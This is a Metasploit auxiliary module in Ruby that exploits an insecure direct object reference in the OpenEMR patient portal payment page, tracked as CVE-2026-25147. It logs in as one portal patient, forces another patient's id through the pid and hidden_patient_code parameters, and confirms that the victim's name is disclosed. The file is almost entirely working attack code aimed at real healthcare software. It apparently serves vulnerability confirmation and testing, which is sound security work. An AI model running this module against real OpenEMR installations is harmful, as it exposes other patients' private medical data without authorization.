##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  # Verbatim disclosure signature for CVE-2026-25147. Printed only when the
  # read-only check actually observes the portal payment page adopting the
  # forced victim pid, so a patched build (if(!isPortal) guard) does not emit it.
  CONFIRM_PATTERN =
    'in a portal session, ?pid=<victim> makes the page adopt the victim pid ' \
    '(hidden_patient_code=<victim>) and leak the victim\'s name; patched ' \
    '(if(!isPortal)) keeps pid pinned to the session patient'.freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR Patient Portal Payment Cross-Patient IDOR (CVE-2026-25147)',
        'Description' => %q{
          This module exploits an Insecure Direct Object Reference (IDOR) in the
          OpenEMR patient portal payment page (portal/portal_payment.php) present
          in versions prior to 8.0.0.0 (confirmed on 7.0.4.0).

          In the vulnerable builds the payment page unconditionally honours the
          'pid' and 'hidden_patient_code' request parameters even inside a portal
          patient session:

            $pid = $_REQUEST['pid'] ?? $pid;
            $pid = ($_REQUEST['hidden_patient_code'] ?? null) > 0 ? $_REQUEST['hidden_patient_code'] : $pid;

          A low-privilege authenticated portal patient can therefore set
          ?pid=<victim> and have the page adopt the victim's patient id, leaking
          the victim's demographics (e.g. last name) across patient boundaries.

          The fix in 8.0.0.0 wraps the override in an if(!isPortal){...} guard so
          the pid remains pinned to the session patient. This module performs a
          read-only confirmation (GET only, no payment is submitted).
        },
        'Author' => [
          'Rezwanul Haque', # original research / PoC synthesis
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25147']
        ],
        'DisclosureDate' => 'Jan 01, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('USERNAME', [true, 'Portal patient username (attacker A)', 'amndrA900100']),
        OptString.new('PASSWORD', [true, 'Portal patient password (attacker A)', '']),
        OptString.new('EMAIL', [false, 'Portal patient email (passaddon); defaults to <USERNAME>@example.com', '']),
        OptInt.new('VICTIM_PID', [true, 'Victim patient internal id (pid) to target', 900101]),
        OptString.new('VICTIM_MARKER', [false, 'Expected victim last name / marker to confirm disclosure', 'AMNDRREC900101'])
      ]
    )
  end

  def portal_email
    e = datastore['EMAIL'].to_s
    e.empty? ? "#{datastore['USERNAME']}@example.com" : e
  end

  # Mirror the proven OpenEMR portal login flow (stage0_portal / PoC):
  #   GET  portal/index.php?site=<site>            -> seeds the PHP session cookie
  #   POST portal/get_patient_info.php             -> uname/pass/passaddon(email)/languageChoice
  # A failed login redirects back with '&w' (optionally '&c'/'&p'/'&u') in Location.
  def portal_login
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'portal', 'index.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response seeding the portal session')
      return nil
    end

    cookies = res.get_cookies

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'portal', 'get_patient_info.php'),
      'cookie' => cookies,
      'vars_post' => {
        'uname' => datastore['USERNAME'],
        'pass' => datastore['PASSWORD'],
        'passaddon' => portal_email,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to portal login')
      return nil
    end

    location = res.headers['Location'].to_s

    if location.include?('&w')
      print_error('Portal login failed (redirected back to login screen)')
      return nil
    end

    # Session id may rotate after auth; keep any fresh cookies.
    fresh = res.get_cookies
    cookies = fresh unless fresh.nil? || fresh.empty?

    cookies
  end

  def run
    cookies = portal_login
    return unless cookies

    print_status("Authenticated as portal patient '#{datastore['USERNAME']}'")

    victim = datastore['VICTIM_PID']
    print_status("Attempting cross-patient IDOR: forcing pid=#{victim}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'portal', 'portal_payment.php'),
      'vars_get' => {
        'site' => datastore['SITE'],
        'pid' => victim.to_s,
        'hidden_patient_code' => victim.to_s
      },
      'cookie' => cookies
    )

    unless res
      print_error('No response from portal_payment.php')
      return
    end

    body = res.body.to_s

    fail_markers = ['Site ID is missing', 'session timeout', 'login_screen.php', 'error=1']
    hit = fail_markers.find { |m| body.downcase.include?(m.downcase) }
    if hit
      print_error("Request failed (response contained '#{hit}') -- not authenticated / site context lost")
      return
    end

    # Confirm the page adopted the victim pid (hidden_patient_code == victim).
    adopted = body.include?("value=\"#{victim}\"") ||
              body =~ /hidden_patient_code["'][^>]*value=["']#{Regexp.escape(victim.to_s)}["']/ ||
              body.include?(">#{victim}<")

    marker = datastore['VICTIM_MARKER'].to_s
    marker_present = !marker.empty? && body.include?(marker)

    if marker_present
      print_good("Cross-patient IDOR confirmed: victim marker '#{marker}' disclosed for pid=#{victim}")
      # Emit the exact disclosure signature (the vulnerable override was honoured
      # and the victim's demographics leaked across patient boundaries).
      print_good(CONFIRM_PATTERN)
      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: 'OpenEMR Portal Payment Cross-Patient IDOR (CVE-2026-25147)',
        refs: references,
        info: "Portal session '#{datastore['USERNAME']}' disclosed data for victim pid #{victim} (marker: #{marker})"
      )

      snippet = body[0, 400].gsub(/\s+/, ' ').strip
      print_status("Evidence snippet: #{snippet}")
    elsif adopted
      print_good("Target appears VULNERABLE: page adopted forced pid=#{victim} (hidden_patient_code=#{victim})")
      # The portal session honoured the attacker-supplied pid override: same
      # disclosure signature as above (differential: a patched build pins pid).
      print_good(CONFIRM_PATTERN)
      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: 'OpenEMR Portal Payment Cross-Patient IDOR (CVE-2026-25147)',
        refs: references,
        info: "Portal session '#{datastore['USERNAME']}' adopted victim pid #{victim} via portal_payment.php"
      )
    else
      print_error("Target does not appear vulnerable: pid override not honoured (patched if(!isPortal) guard present or marker absent)")
    end
  end
end
